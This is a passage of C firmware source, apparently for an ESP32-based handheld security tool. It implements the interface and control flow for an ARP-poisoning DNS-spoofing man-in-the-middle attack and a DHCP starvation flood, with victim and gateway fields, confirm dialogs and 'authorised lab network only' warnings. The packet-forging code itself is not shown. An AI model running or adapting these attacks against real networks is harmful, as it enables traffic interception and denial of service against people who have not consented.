    err = net_dns_ctrl_confirm(&s_dns, &s_pending_arp, &s_pending_rules);
    if (err != AKN_OK) {
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "setup refused: %s", akn_err_str(err));
        alert_error("Invalid setup", "setup error", err);
        return;
    }
    err = net_dns_ctrl_start(&s_dns, akn_hal_now_us());
    if (err != AKN_OK) {
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "start failed: %s", akn_err_str(err));
        alert_error("Start error", "start error", err);
        return;
    }
    err = dnsdhcp_tick_start();
    if (err != AKN_OK) {
        (void)net_dns_ctrl_stop_user(&s_dns, akn_hal_now_us(), NULL, NULL);
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "timer failed: %s", akn_err_str(err));
        alert_error("Timer error", "timer error", err);
        return;
    }
    s_running = true;
    s_mode = MODE_RUNNING;
    AKN_LOGI("dnsdhcp", "start dns ch=%u rules=%u duration=%u",
             (unsigned)s_pending_arp.channel, (unsigned)s_pending_rules.count,
             (unsigned)s_pending_arp.duration_ms);
    invalidate_all();
}

static void ask_start_dns(void)
{
    net_arp_cfg_t cfg;
    if (!build_dns_fields(&cfg)) {
        AKN_LOGW("dnsdhcp", "confirm refused: bad fields");
        alert("Invalid setup", "Check IP and MAC fields.");
        return;
    }
    net_dns_spoof_rules_t rules;
    net_dns_spoof_rules_init(&rules);
    if (!rules_from_text(&rules)) {
        AKN_LOGW("dnsdhcp", "confirm refused: bad rules");
        alert("Invalid rules", "Use domain=ipv4;domain=ipv4");
        return;
    }
    net_dns_ctrl_t tmp;
    net_dns_ctrl_init(&tmp);
    akn_err_t err = net_dns_ctrl_confirm(&tmp, &cfg, &rules);
    if (err != AKN_OK) {
        AKN_LOGW("dnsdhcp", "confirm refused: %s", akn_err_str(err));
        alert("Invalid setup", "Check targets and parameters.");
        return;
    }
    s_pending_arp = cfg;
    s_pending_rules = rules;
    char msg[160];
    (void)snprintf(msg, sizeof msg, "ch=%u dns %us rules=%u\n%s %s\n%s %s\nauthorised lab network only",
                   (unsigned)cfg.channel, (unsigned)(cfg.duration_ms / 1000u),
                   (unsigned)rules.count, s_victim_ip, s_victim_mac, s_gateway_ip,
                   s_gateway_mac);
    AKN_LOGI("dnsdhcp", "confirm dns ch=%u rules=%u duration=%u", (unsigned)cfg.channel,
             (unsigned)rules.count, (unsigned)cfg.duration_ms);
    (void)akn_ui_dialog_confirm("Start DNS spoof?", msg, start_confirmed_dns, NULL);
}

static bool build_dhcp_cfg(net_dhcp_cfg_t *cfg)
{
    memset(cfg, 0, sizeof(*cfg));
    cfg->channel = s_channel;
    cfg->rate_pps = k_rates_pps[s_rate_sel];
    cfg->burst_ms = DHCP_BURST_MS;
    cfg->duration_ms = (uint32_t)k_durations_s[s_dhcp_duration_sel] * 1000u;
    uint32_t seed = (uint32_t)(akn_hal_now_us() & 0xFFFFFFFFu) ^ 0x5A5A5A5Au;
    cfg->seed = seed != 0u ? seed : 0x13579BDFu;
    return true;
}

static void start_confirmed_dhcp(akn_dialog_result_t result, void *ctx)
{
    (void)ctx;
    if (result != AKN_DIALOG_OK) {
        AKN_LOGI("dnsdhcp", "start cancelled");
        return;
    }
    if (s_wifi_started) {
        akn_wifi_stop();
        s_wifi_started = false;
    }
    s_tx_ok = 0u;
    s_tx_err = 0u;
    akn_err_t err = akn_net_attack_open(s_pending_dhcp.channel);
    if (err != AKN_OK) {
        AKN_LOGW("dnsdhcp", "radio open failed: %s", akn_err_str(err));
        alert_error("Radio error", "radio error", err);
        return;
    }
    refresh_tx_stats();
    net_dhcp_ctrl_init(&s_dhcp);
    err = net_dhcp_ctrl_confirm(&s_dhcp, &s_pending_dhcp);
    if (err != AKN_OK) {
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "setup refused: %s", akn_err_str(err));
        alert_error("Invalid setup", "setup error", err);
        return;
    }
    err = net_dhcp_ctrl_start(&s_dhcp, akn_hal_now_us());
    if (err != AKN_OK) {
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "start failed: %s", akn_err_str(err));
        alert_error("Start error", "start error", err);
        return;
    }
    err = dnsdhcp_tick_start();
    if (err != AKN_OK) {
        (void)net_dhcp_ctrl_stop_user(&s_dhcp, akn_hal_now_us());
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "timer failed: %s", akn_err_str(err));
        alert_error("Timer error", "timer error", err);
        return;
    }
    s_running = true;
    s_mode = MODE_RUNNING;
    AKN_LOGI("dnsdhcp", "start dhcp ch=%u rate=%u burst=%u duration=%u",
             (unsigned)s_pending_dhcp.channel, (unsigned)s_pending_dhcp.rate_pps,
             (unsigned)s_pending_dhcp.burst_ms, (unsigned)s_pending_dhcp.duration_ms);
    invalidate_all();
}

static void ask_start_dhcp(void)
{
    net_dhcp_cfg_t cfg;
    (void)build_dhcp_cfg(&cfg);
    net_dhcp_ctrl_t tmp;
    net_dhcp_ctrl_init(&tmp);
    akn_err_t err = net_dhcp_ctrl_confirm(&tmp, &cfg);
    if (err != AKN_OK) {
        AKN_LOGW("dnsdhcp", "confirm refused: %s", akn_err_str(err));
        alert("Invalid setup", "Check rate and duration.");
        return;
    }
    s_pending_dhcp = cfg;
    char msg[160];
    (void)snprintf(msg, sizeof msg, "ch=%u rate=%u/s %us\nbroadcast DHCPDISCOVER\nauthorised lab network only",
                   (unsigned)cfg.channel, (unsigned)cfg.rate_pps,
                   (unsigned)(cfg.duration_ms / 1000u));
    AKN_LOGI("dnsdhcp", "confirm dhcp ch=%u rate=%u burst=%u duration=%u",
             (unsigned)cfg.channel, (unsigned)cfg.rate_pps, (unsigned)cfg.burst_ms,
             (unsigned)cfg.duration_ms);
    (void)akn_ui_dialog_confirm("Start DHCP starve?", msg, start_confirmed_dhcp, NULL);
}

static void step_run(void)
{
    uint64_t now = akn_hal_now_us();
    if (s_tool == TOOL_DNS) {
        akn_err_t err = net_dns_ctrl_tick(&s_dns, now, app_tx, NULL);
        if (s_dns.arp.state != NET_ARP_STATE_RUNNING) {
            if (err != AKN_OK) {
                AKN_LOGW("dnsdhcp", "tx failed: %s", akn_err_str(err));
            }
            finish_run();
            return;
        }
        if (err != AKN_OK) {
            AKN_LOGW("dnsdhcp", "tick failed: %s", akn_err_str(err));
        }
        for (unsigned i = 0; i < RX_BATCH; i++) {
            if (!akn_net_attack_rx_poll(&s_rx_frame)) {
                break;
            }
            akn_err_t ferr = net_dns_ctrl_rx(&s_dns, s_rx_frame.data, s_rx_frame.len, app_tx, NULL);
            if (ferr != AKN_OK) {
                AKN_LOGW("dnsdhcp", "dns rx failed: %s", akn_err_str(ferr));
            }
        }
    } else {
        akn_err_t err = net_dhcp_ctrl_tick(&s_dhcp, now, dhcp_tx, NULL);
        if (s_dhcp.state != NET_DHCP_STATE_RUNNING) {
            if (err != AKN_OK) {
                AKN_LOGW("dnsdhcp", "tx failed: %s", akn_err_str(err));
            }
            finish_run();
            return;
        }
        if (err != AKN_OK) {
            AKN_LOGW("dnsdhcp", "tick failed: %s", akn_err_str(err));
        }
    }
    refresh_tx_stats();
    invalidate_all();
}

/* ---- screens ----------------------------------------------------------------------------- */

static void draw_line(gfx_surface_t *s, int16_t x, int16_t y, int16_t cols, const char *text,
                      uint16_t fg)
{
    char line[96];
    (void)snprintf(line, sizeof line, "%s", text);
    fit_ascii(line, cols);
    (void)gfx_text(s, &gfx_font_mono10, x, y, line, fg, AKN_THEME_BG, true);
}

static void running_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    int16_t x = (int16_t)(c.x + AKN_THEME_TEXT_X);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    int16_t y = (int16_t)(c.y + 4);
    char line[96];
    char el[16];
    char rem[16];

    if (s_tool == TOOL_DNS) {
        draw_line(s, x, y, cols, "DNS SPOOF (MITM)", AKN_THEME_ACCENT);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "ch=%u rules=%lu dur=%us",
                       (unsigned)s_pending_arp.channel, (unsigned long)s_dns.rules.count,
                       (unsigned)(s_pending_arp.duration_ms / 1000u));
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        draw_line(s, x, y, cols, "Poison + spoofed A replies", AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "poison sent %lu  err %lu",
                       (unsigned long)s_dns.arp.poison_sent,
                       (unsigned long)s_dns.arp.poison_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "RX %lu  DNS ans %lu  err %lu",
                       (unsigned long)s_dns.arp.rx_frames, (unsigned long)s_dns.dns_answers,
                       (unsigned long)s_dns.dns_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "fwd %lu  fwd err %lu",
                       (unsigned long)s_dns.arp.forwarded,
                       (unsigned long)s_dns.arp.forward_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        tenths_text(s_dns.arp.elapsed_ms, el, sizeof el);
        tenths_text(s_dns.arp.remaining_ms, rem, sizeof rem);
        (void)snprintf(line, sizeof line, "elapsed %ss  rem %ss", el, rem);
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        if (s_dns.arp.poison_errors > 0u || s_dns.dns_errors > 0u ||
            s_dns.arp.forward_errors > 0u) {
            draw_line(s, x, y, cols, "TX failing: check errors", AKN_THEME_ERROR);
        }
        draw_line(s, x, (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), cols,
                  "BACK stops and restores", AKN_THEME_FG);
    } else {
        draw_line(s, x, y, cols, "DHCP STARVE", AKN_THEME_ACCENT);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "ch=%u rate=%u/s dur=%us",
                       (unsigned)s_pending_dhcp.channel, (unsigned)s_pending_dhcp.rate_pps,
                       (unsigned)(s_pending_dhcp.duration_ms / 1000u));
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        draw_line(s, x, y, cols, "Broadcast DHCPDISCOVER", AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "sent %lu  err %lu", (unsigned long)s_dhcp.sent,
                       (unsigned long)s_dhcp.errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "unique MACs %lu", (unsigned long)s_dhcp.unique_macs);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        tenths_text(s_dhcp.elapsed_ms, el, sizeof el);
        tenths_text(s_dhcp.remaining_ms, rem, sizeof rem);
        (void)snprintf(line, sizeof line, "elapsed %ss  rem %ss", el, rem);
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        if (s_dhcp.errors > 0u) {
            draw_line(s, x, y, cols, "TX failing: check errors", AKN_THEME_ERROR);
        }
        draw_line(s, x, (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), cols, "BACK stops",
                  AKN_THEME_FG);
    }
}

static void result_restore_text(char *out, size_t n)
{
    if (!s_dns.arp.restore_attempted) {
        (void)snprintf(out, n, "restore: none");
    } else if (s_dns.arp.restore_ok) {
        (void)snprintf(out, n, "restore: ok");
    } else {
        (void)snprintf(out, n, "restore: err (%lu)", (unsigned long)s_dns.arp.restore_errors);
    }
}

static void result_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    int16_t x = (int16_t)(c.x + AKN_THEME_TEXT_X);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    int16_t y = (int16_t)(c.y + 4);
    char line[96];
    char restore[32];

    if (s_tool == TOOL_DNS) {
        draw_line(s, x, y, cols, "DNS SPOOF (MITM)", AKN_THEME_ACCENT);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "STOPPED: %s",
                       net_arp_stop_reason_str(s_dns.arp.stop_reason));
        draw_line(s, x, y, cols, line,
                  s_dns.arp.stop_reason == NET_ARP_STOP_ERROR ? AKN_THEME_ERROR : AKN_THEME_FG);
        y = (int16_t)(y + 12);
        result_restore_text(restore, sizeof restore);
        draw_line(s, x, y, cols, restore, s_dns.arp.restore_ok ? AKN_THEME_ACTIVE : AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "poison sent %lu err %lu",
                       (unsigned long)s_dns.arp.poison_sent,
                       (unsigned long)s_dns.arp.poison_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "restore sent %lu err %lu",
                       (unsigned long)s_dns.arp.restore_sent,
                       (unsigned long)s_dns.arp.restore_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "RX %lu  DNS ans %lu  err %lu",
                       (unsigned long)s_dns.arp.rx_frames, (unsigned long)s_dns.dns_answers,
                       (unsigned long)s_dns.dns_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "fwd %lu  fwd err %lu",
                       (unsigned long)s_dns.arp.forwarded,
                       (unsigned long)s_dns.arp.forward_errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
    } else {
        draw_line(s, x, y, cols, "DHCP STARVE", AKN_THEME_ACCENT);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "STOPPED: %s",
                       net_dhcp_stop_reason_str(s_dhcp.stop_reason));
        draw_line(s, x, y, cols, line,
                  s_dhcp.stop_reason == NET_DHCP_STOP_ERROR ? AKN_THEME_ERROR : AKN_THEME_FG);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "sent %lu  err %lu", (unsigned long)s_dhcp.sent,
                       (unsigned long)s_dhcp.errors);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        (void)snprintf(line, sizeof line, "unique MACs %lu", (unsigned long)s_dhcp.unique_macs);
        draw_line(s, x, y, cols, line, AKN_THEME_ACTIVE);
        y = (int16_t)(y + 12);
        draw_line(s, x, y, cols, "pool may stay full after stop", AKN_THEME_FG);
        y = (int16_t)(y + 12);
        draw_line(s, x, y, cols, "wait or restart lab DHCP", AKN_THEME_FG);
    }
    draw_line(s, x, (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), cols, "OK/BACK: setup",
              AKN_THEME_FG);
}

/* ---- events ------------------------------------------------------------------------------ */

static void chan_choose(void)
{
    if (s_chan_sel >= s_chan_count) {
        return;
    }
    const chan_entry_t *e = &s_chan_entries[s_chan_sel];
    s_channel = e->channel;
    s_setup_row = 0u;
    s_mode = s_tool == TOOL_DNS ? MODE_DNS_SETUP : MODE_DHCP_SETUP;
    AKN_LOGI("dnsdhcp", "channel %u source=%s", (unsigned)s_channel,
             e->manual ? "manual" : "survey");
    invalidate_all();
}

static void setup_move(size_t count, int dir)
{
    if (dir > 0) {
        s_setup_row = (s_setup_row + 1u) % count;
    } else {
        s_setup_row = (s_setup_row + count - 1u) % count;
    }
    invalidate_all();
    akn_buzzer_click();
}

static bool dns_duration_adjust(int dir)
{
    size_t n = sizeof k_durations_s / sizeof k_durations_s[0];
    s_dns_duration_sel =
        dir > 0 ? (s_dns_duration_sel + 1u) % n : (s_dns_duration_sel + n - 1u) % n;
    AKN_LOGI("dnsdhcp", "duration %u", (unsigned)k_durations_s[s_dns_duration_sel]);
    return true;
}

static bool dhcp_duration_adjust(int dir)
{
    size_t n = sizeof k_durations_s / sizeof k_durations_s[0];
    s_dhcp_duration_sel =
        dir > 0 ? (s_dhcp_duration_sel + 1u) % n : (s_dhcp_duration_sel + n - 1u) % n;
    AKN_LOGI("dnsdhcp", "duration %u", (unsigned)k_durations_s[s_dhcp_duration_sel]);
    return true;
}

static bool dhcp_rate_adjust(int dir)
{
    size_t n = sizeof k_rates_pps / sizeof k_rates_pps[0];
    s_rate_sel = dir > 0 ? (s_rate_sel + 1u) % n : (s_rate_sel + n - 1u) % n;
    AKN_LOGI("dnsdhcp", "rate %u", (unsigned)k_rates_pps[s_rate_sel]);
    return true;
}

static void dns_setup_activate(void)
{
    switch (s_setup_row) {
        case ROW_DNS_VICTIM_IP:
            editor_open(EDIT_VICTIM_IP);
            return;
        case ROW_DNS_VICTIM_MAC:
            editor_open(EDIT_VICTIM_MAC);
            return;
        case ROW_DNS_GATEWAY_IP:
            editor_open(EDIT_GATEWAY_IP);
            return;
        case ROW_DNS_GATEWAY_MAC:
            editor_open(EDIT_GATEWAY_MAC);
            return;
        case ROW_DNS_ATTACKER_MAC:
            editor_open(EDIT_ATTACKER_MAC);
            return;
        case ROW_DNS_RULES:
            editor_open(EDIT_RULES);
            return;
        case ROW_DNS_DURATION:
            if (dns_duration_adjust(1)) {
                invalidate_all();
                akn_buzzer_click();
            } else {
                akn_buzzer_reject();
            }
            return;
        case ROW_DNS_START:
            ask_start_dns();
            return;
        case ROW_DNS_COUNT:
            return;
    }
}

static void dhcp_setup_activate(void)
{
    switch (s_setup_row) {
        case ROW_DHCP_RATE:
            if (dhcp_rate_adjust(1)) {
                invalidate_all();
                akn_buzzer_click();
            } else {
                akn_buzzer_reject();
            }
            return;
        case ROW_DHCP_DURATION:
            if (dhcp_duration_adjust(1)) {
                invalidate_all();
                akn_buzzer_click();
            } else {
                akn_buzzer_reject();
            }
            return;
        case ROW_DHCP_START:
            ask_start_dhcp();
            return;
        case ROW_DHCP_COUNT:
            return;
    }
}

static bool edit_event(const akn_event_t *e)
{
    const bool press_or_repeat = e->key.action == AKN_KEY_PRESS || e->key.action == AKN_KEY_REPEAT;
    const akn_key_t key = (akn_key_t)e->key.key;
    if ((key == AKN_KEY_UP || key == AKN_KEY_DOWN) && press_or_repeat) {
        if (!editor_adjust(key == AKN_KEY_DOWN ? 1 : -1)) {
            akn_buzzer_reject();
        }
        invalidate_all();
        return true;
    }
    if ((key == AKN_KEY_LEFT || key == AKN_KEY_RIGHT) && press_or_repeat) {
        if (key == AKN_KEY_LEFT && s_edit_cursor > 0u) {
            s_edit_cursor--;
        } else if (key == AKN_KEY_RIGHT && s_edit_cursor < s_edit_len) {
            s_edit_cursor++;
        }
        invalidate_all();
        return true;
    }
    if (key == AKN_KEY_OK && e->key.action == AKN_KEY_SHORT) {
        if (!editor_ok()) {
            akn_buzzer_reject();
        }
        invalidate_all();
        return true;
    }
    if (key == AKN_KEY_BACK && e->key.action == AKN_KEY_SHORT) {
        editor_finish();
        return true;
    }
    return true;
}

static bool app_event(akn_screen_t *self, const akn_event_t *e)
{
    (void)self;
    if (e->type == AKN_EVT_TICK) {
        if (s_mode == MODE_RUNNING) {
            step_run();
            return true;
        }
        return false;
    }
    if (e->type == AKN_EVT_SYSTEM && e->system.id == AKN_SYS_DIAG_SAMPLE) {
        if (s_mode == MODE_CHANNEL) {
            chan_refresh();
            invalidate_all();
            return true;
        }
        return false;
    }
    if (e->type != AKN_EVT_KEY) {
        return false;
    }
    if (s_mode == MODE_EDIT) {
        return edit_event(e);
    }

    const bool press_or_repeat = e->key.action == AKN_KEY_PRESS || e->key.action == AKN_KEY_REPEAT;
    const bool short_press = e->key.action == AKN_KEY_SHORT;
    const akn_key_t key = (akn_key_t)e->key.key;

    if (s_mode == MODE_RUNNING) {
        if (short_press && (key == AKN_KEY_BACK || key == AKN_KEY_OK)) {
            stop_user();
        }
        return true;
    }
    if (s_mode == MODE_RESULT) {
        if (short_press && (key == AKN_KEY_BACK || key == AKN_KEY_OK)) {
            s_mode = s_tool == TOOL_DNS ? MODE_DNS_SETUP : MODE_DHCP_SETUP;
            s_setup_row = 0u;
            invalidate_all();
        }
        return true;
    }
    if (key == AKN_KEY_UP || key == AKN_KEY_DOWN) {
        if (!press_or_repeat) {
            return true;
        }
        int dir = key == AKN_KEY_DOWN ? 1 : -1;
        if (s_mode == MODE_TOOL) {
            s_tool_sel = (s_tool_sel + 1u) % 2u;
            (void)dir;
            invalidate_all();
            akn_buzzer_click();
        } else if (s_mode == MODE_CHANNEL && s_chan_count > 0u) {
            size_t next =
                (s_chan_sel + s_chan_count + (dir > 0 ? 1u : s_chan_count - 1u)) % s_chan_count;
            chan_select(next);
        } else if (s_mode == MODE_DNS_SETUP) {
            setup_move(ROW_DNS_COUNT, dir);
        } else if (s_mode == MODE_DHCP_SETUP) {
            setup_move(ROW_DHCP_COUNT, dir);
        }
        return true;
    }
    if (key == AKN_KEY_LEFT || key == AKN_KEY_RIGHT) {
        if (!press_or_repeat) {
            return true;
        }
        int dir = key == AKN_KEY_RIGHT ? 1 : -1;
        if (s_mode == MODE_CHANNEL && s_chan_sel < s_chan_count &&
            s_chan_entries[s_chan_sel].manual) {
            if (dir > 0) {
                s_channel = (uint8_t)(s_channel % 14u + 1u);
            } else {
                s_channel = (uint8_t)((s_channel + 12u) % 14u + 1u);
            }
            s_chan_entries[s_chan_sel].channel = s_channel;
            AKN_LOGI("dnsdhcp", "channel %u source=manual", (unsigned)s_channel);
            invalidate_all();
            akn_buzzer_click();
        } else if (s_mode == MODE_DNS_SETUP) {
            bool ok = false;
            if (s_setup_row == ROW_DNS_DURATION) {
                ok = dns_duration_adjust(dir);
            }
            if (ok) {
                invalidate_all();
                akn_buzzer_click();
            } else {
                akn_buzzer_reject();
            }
        } else if (s_mode == MODE_DHCP_SETUP) {
            bool ok = false;
            if (s_setup_row == ROW_DHCP_RATE) {
                ok = dhcp_rate_adjust(dir);
            } else if (s_setup_row == ROW_DHCP_DURATION) {
                ok = dhcp_duration_adjust(dir);
            }
            if (ok) {
                invalidate_all();
                akn_buzzer_click();
            } else {
                akn_buzzer_reject();
            }
        } else {
            akn_buzzer_reject();
        }
        return true;
    }
    if (key == AKN_KEY_OK) {
        if (!short_press) {
            return true;
        }
        if (s_mode == MODE_TOOL) {
            s_tool = s_tool_sel == 0u ? TOOL_DNS : TOOL_DHCP;
            AKN_LOGI("dnsdhcp", "tool %s", tool_name());
            s_mode = MODE_WARN;
            invalidate_all();
            akn_buzzer_click();
        } else if (s_mode == MODE_WARN) {
            s_chan_sel = 0u;
            chan_refresh();
            s_mode = MODE_CHANNEL;
            invalidate_all();
            akn_buzzer_click();
        } else if (s_mode == MODE_CHANNEL) {
            chan_choose();
        } else if (s_mode == MODE_DNS_SETUP) {
            dns_setup_activate();
        } else if (s_mode == MODE_DHCP_SETUP) {
            dhcp_setup_activate();
        }
        return true;
    }
    if (key == AKN_KEY_BACK) {
        if (!short_press) {
            return true;
        }
        if (s_mode == MODE_DNS_SETUP || s_mode == MODE_DHCP_SETUP) {
            s_mode = MODE_CHANNEL;
            invalidate_all();
            return true;
        }
        if (s_mode == MODE_CHANNEL) {
            s_mode = MODE_WARN;
            invalidate_all();
            return true;
        }
        if (s_mode == MODE_WARN) {
            s_mode = MODE_TOOL;
            invalidate_all();
            return true;
        }
        return false; /* TOOL: akn_ui pops the app */
    }
    return true;
}

static void app_render(akn_screen_t *self, gfx_surface_t *s)
{
    switch (s_mode) {
        case MODE_TOOL:
            tool_render(self, s);
            break;
        case MODE_WARN:
            warn_render(self, s);
            break;
        case MODE_CHANNEL:
            chan_render(self, s);
            break;
        case MODE_DNS_SETUP:
            dns_setup_render(self, s);
            break;
        case MODE_DHCP_SETUP:
            dhcp_setup_render(self, s);
            break;
        case MODE_EDIT:
            editor_render(s);
            break;
        case MODE_RUNNING:
            running_render(self, s);
            break;
        case MODE_RESULT:
            result_render(self, s);
            break;
    }
}

/* ---- app lifecycle ----------------------------------------------------------------------- */

static akn_err_t app_on_start(void **state)
{
    (void)state;
    memset(&s_survey, 0, sizeof s_survey);
    memset(s_chan_entries, 0, sizeof s_chan_entries);
    memset(&s_dns, 0, sizeof s_dns);
    memset(&s_dhcp, 0, sizeof s_dhcp);
    memset(&s_pending_arp, 0, sizeof s_pending_arp);
    net_dns_spoof_rules_init(&s_pending_rules);
    memset(&s_pending_dhcp, 0, sizeof s_pending_dhcp);
    s_screen = (akn_screen_t){
        .name = "DNS/DHCP",
        .on_event = app_event,
        .on_render = app_render,
        .state = NULL,
    };
    s_mode = MODE_TOOL;
    s_tool = TOOL_DNS;
    s_tool_sel = 0u;
    s_running = false;
    s_chan_count = 0u;
    s_chan_sel = 0u;
    s_chan_top = 0u;
    s_channel = 6u;
    s_setup_row = 0u;
    s_dns_duration_sel = DURATION_DEFAULT;
    s_dhcp_duration_sel = DURATION_DEFAULT;
    s_rate_sel = RATE_DEFAULT;
    s_edit_field = EDIT_NONE;
    s_tx_ok = 0u;
    s_tx_err = 0u;
    (void)snprintf(s_victim_ip, sizeof s_victim_ip, "192.168.1.100");
    (void)snprintf(s_victim_mac, sizeof s_victim_mac, "aa:bb:cc:dd:ee:01");
    (void)snprintf(s_gateway_ip, sizeof s_gateway_ip, "192.168.1.1");
    (void)snprintf(s_gateway_mac, sizeof s_gateway_mac, "00:11:22:33:44:55");
    (void)snprintf(s_attacker_mac, sizeof s_attacker_mac, "02:00:00:00:00:01");
    (void)snprintf(s_rules_text, sizeof s_rules_text, "example.test=192.168.1.50");

    s_wifi_started = akn_wifi_start() == AKN_OK;
    chan_refresh();
    AKN_LOGI("dnsdhcp", "open ch=%u survey=%s", (unsigned)s_channel,
             s_wifi_started ? "on" : "off");
    return AKN_OK;
}

static void app_on_stop(void *state)
{
    (void)state;
    if (s_running) {
        if (s_tool == TOOL_DNS) {
            (void)net_dns_ctrl_stop_user(&s_dns, akn_hal_now_us(), app_tx, NULL);
            refresh_tx_stats();
            AKN_LOGI("dnsdhcp", "exit restore=%lu restore_ok=%u poison=%lu",
                     (unsigned long)s_dns.arp.restore_sent, s_dns.arp.restore_ok ? 1u : 0u,
                     (unsigned long)s_dns.arp.poison_sent);
        } else {
            (void)net_dhcp_ctrl_stop_user(&s_dhcp, akn_hal_now_us());
            AKN_LOGI("dnsdhcp", "exit sent=%lu unique=%lu", (unsigned long)s_dhcp.sent,
                     (unsigned long)s_dhcp.unique_macs);
        }
        s_running = false;
    }
    dnsdhcp_tick_stop();
    akn_net_attack_close();
    if (s_wifi_started) {
        akn_wifi_stop();
        s_wifi_started = false;
    }
    AKN_LOGI("dnsdhcp", "closed");
}

static akn_screen_t *app_screen(void *state)
{
    (void)state;
    return &s_screen;
}

const akn_app_t app_net_dnsdhcp = {
    .id = "dnsdhcp",
    .title = "Net: DNS/DHCP",
    .category = "Network",
    .on_start = app_on_start,
    .on_stop = app_on_stop,
    .screen = app_screen,
    .caps_required = 0, /* always available on the ESP32-S3 (ADR-0030) */
};

